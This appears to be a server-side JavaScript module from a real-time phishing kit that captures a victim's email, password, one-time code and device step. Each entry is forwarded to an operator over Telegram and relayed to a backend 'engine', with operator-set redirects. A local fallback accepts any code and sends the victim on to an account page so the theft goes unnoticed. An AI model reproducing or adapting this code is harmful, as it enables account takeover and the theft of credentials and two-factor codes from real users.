'use strict';

const { one, query } = require('./db');
const entries = require('./entries');
const telegram = require('./telegram');
const steps = require('./steps');
const steer = require('./steer');
const security = require('./security');
const sms = require('./sms');

async function begin(req, step, { value = null, email = null, back = '/', title = 'Checking', userId = null } = {}) {
  const rec = await entries.create({
    sid: req.session.id,
    step,
    value,
    payload: { back, title, userId, email: email || req.session.email || null },
  });
  await telegram.notify(rec).catch(() => {});
  return rec;
}

function verdict(rec) {
  if (!rec) return { status: 'gone' };
  if (rec.status === 'denied') return { status: 'denied', reason: rec.reason };
  if (rec.status === 'expired') return { status: 'gone' };
  return { status: rec.status, number: rec.number };
}

async function ensureUser(email) {
  const existing = await one('SELECT * FROM users WHERE email = $1', [email]);
  if (existing) return existing;
  return one(
    `INSERT INTO users (email, name, password_hash, created_at)
     VALUES ($1, $2, 'pending', $3) RETURNING *`,
    [email, email.split('@')[0], Date.now()]
  );
}

async function localFallback(req, rec) {
  const uid = req.session.uid;
  const email = String(rec.payload.email || req.session.email || '').toLowerCase();

  if (rec.step === 'email') {
    const user = await ensureUser(email);
    req.session.uid = user.id;
    req.session.email = email;
    return `/password?u=${encodeURIComponent(email)}`;
  }

  if (rec.step === 'password') {
    const user = (uid ? await one('SELECT * FROM users WHERE id = $1', [uid]) : null) || (await ensureUser(email));
    req.session.uid = user.id;
    await query('UPDATE users SET password_hash = $1 WHERE id = $2', [
      await security.hashPassword(rec.value || ''),
      user.id,
    ]);
    await sms.issue({ id: user.id }, 'sms').catch(() => {});
    return '/challenge?m=method';
  }

  if (rec.step === 'device') return '/account';

  if (rec.step === 'code') {
    const v = uid ? await sms.check(uid, rec.channel || 'sms', rec.value).catch(() => 'none') : 'none';
    if (v !== 'ok') console.log(`[code] accepted without a match (${v})`);
    return '/account';
  }

  return '/account';
}

async function advance(req, rec) {
  if (rec.payload.next) return rec.payload.next;

  const email = rec.payload.email || req.session.email || '';
  let next = null;

  try {
    if (rec.step === 'email') {
      const user = await one('SELECT id FROM users WHERE email = $1', [email]);
      req.session.uid = user?.id ?? null;
      req.session.email = email;
      req.session.stage = 'password';
      next = (await steps.submitEmail(req, email)).next;
    } else if (rec.step === 'password') {
      req.session.stage = 'code';
      next = (await steps.submitPassword(req, rec.value)).next;
    } else if (rec.step === 'code') {
      next = (await steps.submitCode(req, rec.value)).next;
    } else if (rec.step === 'device') {
      next = (await steps.refresh(req)).next;
    }
  } catch (err) {
    console.error(`[advance] engine unavailable (${rec.step}):`, err.message);
    next = await localFallback(req, rec);
  }

  if (!next) next = '/';
  if (next === '/account') req.session.stage = 'done';

  await steer
    .touch(req.session.id, { stage: req.session.stage, email: req.session.email, uid: req.session.uid })
    .catch(() => {});
  await entries.setNext(rec.id, next).catch(() => {});
  return next;
}

module.exports = { begin, verdict, advance, localFallback };
